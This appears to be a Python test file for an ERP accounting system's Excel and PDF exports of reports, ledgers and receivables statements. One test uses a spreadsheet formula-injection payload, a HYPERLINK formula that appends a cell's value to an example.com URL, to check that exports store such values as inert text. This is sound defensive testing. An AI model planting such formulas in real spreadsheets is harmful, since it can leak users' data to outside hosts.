"""帳簿、報表與對帳單的 Excel、PDF 匯出（Task 12）。"""

import io

from openpyxl import load_workbook
from pypdf import PdfReader

from src.modules.erp.accounting.ledger import pdf, xlsx
from src.modules.erp.common import xlsx_text
from src.modules.erp.costing import reports as costing_reports
from tests.erp.accounting.helpers import ACC, AccUser
from tests.erp.accounting.ledger_helpers import BOOKS, REPORTS, url
from tests.prod_helpers import TAX_IDS


def _pdf_text(content: bytes) -> str:
    return "\n".join(page.extract_text() for page in PdfReader(io.BytesIO(content)).pages)


def test_xlsx_and_pdf(acc_owner: AccUser):
    acc_owner.books(opening="2026-10-01")
    customer = acc_owner.create_customer("好客商行")
    acc_owner.post_voucher("2026-10-01", [("cash", 300000, 0), ("3111", 0, 300000)], "股東投入")
    for day in range(1, 29):
        acc_owner.receivable(customer, 1000 + day, date=f"2026-11-{day:02d}")

    tb = url(f"{REPORTS}/trial-balance", to="202611", basis="movement", **{"from": "202611"})
    res = acc_owner.get(f"{tb}&format=xlsx")
    assert res.status_code == 200, res.text
    assert res.headers["content-type"] == xlsx.MEDIA_TYPE
    assert "attachment" in res.headers["content-disposition"]
    sheet = load_workbook(io.BytesIO(res.content)).active
    assert "甲公司" in sheet.cell(row=1, column=1).value
    assert TAX_IDS[0] in sheet.cell(row=1, column=1).value
    assert sheet.cell(row=2, column=1).value == "試算表（本期發生額）"
    values = [c.value for c in sheet[6]]
    assert values[:2] == ["科目", "期初餘額"]
    # 金額是數字，不是文字
    numbers = [c.value for row in sheet.iter_rows(min_row=7) for c in row[1:] if c.value]
    assert numbers and all(isinstance(n, int) for n in numbers)

    journal = url(f"{BOOKS}/journal", **{"from": "2026-11-01", "to": "2026-11-30"})
    res = acc_owner.get(f"{journal}&format=pdf")
    assert res.status_code == 200, res.text
    assert res.headers["content-type"] == "application/pdf"
    assert res.content.startswith(b"%PDF")
    text = _pdf_text(res.content)
    assert TAX_IDS[0] in text
    assert "第 1 頁" in text
    pages = len(PdfReader(io.BytesIO(res.content)).pages)
    assert pages > 1 and f"共 {pages} 頁" in text
    assert "日記簿" in text and "好客商行" in text

    # 四張報表與三種帳簿都能匯出
    ar = acc_owner.acc_account_id("ar")
    for path in (
        url(f"{REPORTS}/income", to="202611", **{"from": "202611"}),
        url(f"{REPORTS}/balance-sheet", as_of="202611"),
        url(f"{REPORTS}/equity", fiscal_year="2026"),
        url(f"{BOOKS}/general", account_id=ar, **{"from": "2026-11-01", "to": "2026-11-30"}),
        url(f"{BOOKS}/subsidiary", account_id=ar, **{"from": "2026-11-01", "to": "2026-11-30"}),
    ):
        for fmt in ("xlsx", "pdf"):
            res = acc_owner.get(f"{path}&format={fmt}")
            assert res.status_code == 200, (path, fmt, res.text)
    assert acc_owner.get(f"{tb}&format=csv").status_code == 422

    # 應收對帳單（arap:read）
    statement = url(
        f"{ACC}/ar/statement",
        party_kind="customer",
        party_id=customer,
        **{"from": "2026-11-01", "to": "2026-11-30"},
    )
    res = acc_owner.get(f"{statement}&format=pdf")
    assert res.status_code == 200, res.text
    assert "好客商行" in _pdf_text(res.content)
    res = acc_owner.get(f"{statement}&format=xlsx")
    assert res.status_code == 200
    sheet = load_workbook(io.BytesIO(res.content)).active
    assert sheet.cell(row=2, column=1).value == "應收對帳單—好客商行"
    # 不帶 format 仍是原本的 JSON
    assert acc_owner.ok(acc_owner.get(statement))["closing"] == sum(1000 + d for d in range(1, 29))


def test_pdf_font_fallback():
    """字型檔不存在時改用內建的 CID 字型，仍能產生 PDF。"""
    header = {
        "company": "甲公司",
        "tax_id": "22099131",
        "period": "2026 年 11 月",
        "printed_at": "2026-11-30 10:00",
        "printed_by": "王小明",
    }
    columns = [{"key": "label", "label": "項目", "numeric": False}]
    columns.append({"key": "amount", "label": "金額", "numeric": True})
    rows = [{"cells": {"label": "銷貨收入", "amount": 12345}, "level": 1}]
    content = pdf.render("損益表", header, columns, rows, font_path="/nonexistent/font.ttc")
    assert content.startswith(b"%PDF")
    text = _pdf_text(content)
    assert "22099131" in text and "第 1 頁／共 1 頁" in text and "12,345" in text
    assert pdf.font_name("/nonexistent/font.ttc") == pdf.FALLBACK_FONT


def test_xlsx_titles_and_formula_text(acc_owner: AccUser):
    """工作表名稱含 `/` 等字元時仍能匯出（I1）；以 `=` 開頭的摘要與名稱存成純文字（I3）。"""
    acc_owner.books(opening="2026-10-01")
    customer = acc_owner.create_customer("A/B 貿易")
    acc_owner.receivable(customer, 1200, date="2026-11-03")
    formula = '=HYPERLINK("http://example.com/?"&A1,"好客商行")'
    acc_owner.post_voucher("2026-11-05", [("cash", 300, 0), ("sales_revenue", 0, 300)], formula)
    ar = acc_owner.acc_account_id("ar")
    for path in (
        url(
            f"{ACC}/ar/statement",
            party_kind="customer",
            party_id=customer,
            **{"from": "2026-11-01", "to": "2026-11-30"},
        ),
        url(
            f"{BOOKS}/subsidiary",
            account_id=ar,
            party_kind="customer",
            party_id=customer,
            **{"from": "2026-11-01", "to": "2026-11-30"},
        ),
    ):
        res = acc_owner.get(f"{path}&format=xlsx")
        assert res.status_code == 200, (path, res.text)
        book = load_workbook(io.BytesIO(res.content))
        assert "/" not in book.active.title and len(book.active.title) <= 31
        assert "A/B 貿易" in "".join(
            str(c.value) for row in book.active.iter_rows() for c in row if c.value
        )
    assert (
        xlsx_text.sheet_title("應收對帳單—A/B:[x]*?\\" + "長" * 40)
        == ("應收對帳單—A_B__x____" + "長" * 31)[:31]
    )

    res = acc_owner.get(
        url(f"{BOOKS}/journal", format="xlsx", **{"from": "2026-11-01", "to": "2026-11-30"})
    )
    assert res.status_code == 200
    sheet = load_workbook(io.BytesIO(res.content)).active
    cells = [c for row in sheet.iter_rows() for c in row if c.value == formula]
    assert cells and all(c.data_type == "s" for c in cells)

    # 庫存報表（子專案 2）的 Excel 用同一個防護
    content = costing_reports.xlsx(["名稱"], [[formula], ["+886"], ["一般"]])
    sheet = load_workbook(io.BytesIO(content)).active
    assert [(c.value, c.data_type) for c in sheet["A"]][1:] == [
        (formula, "s"),
        ("+886", "s"),
        ("一般", "s"),
    ]
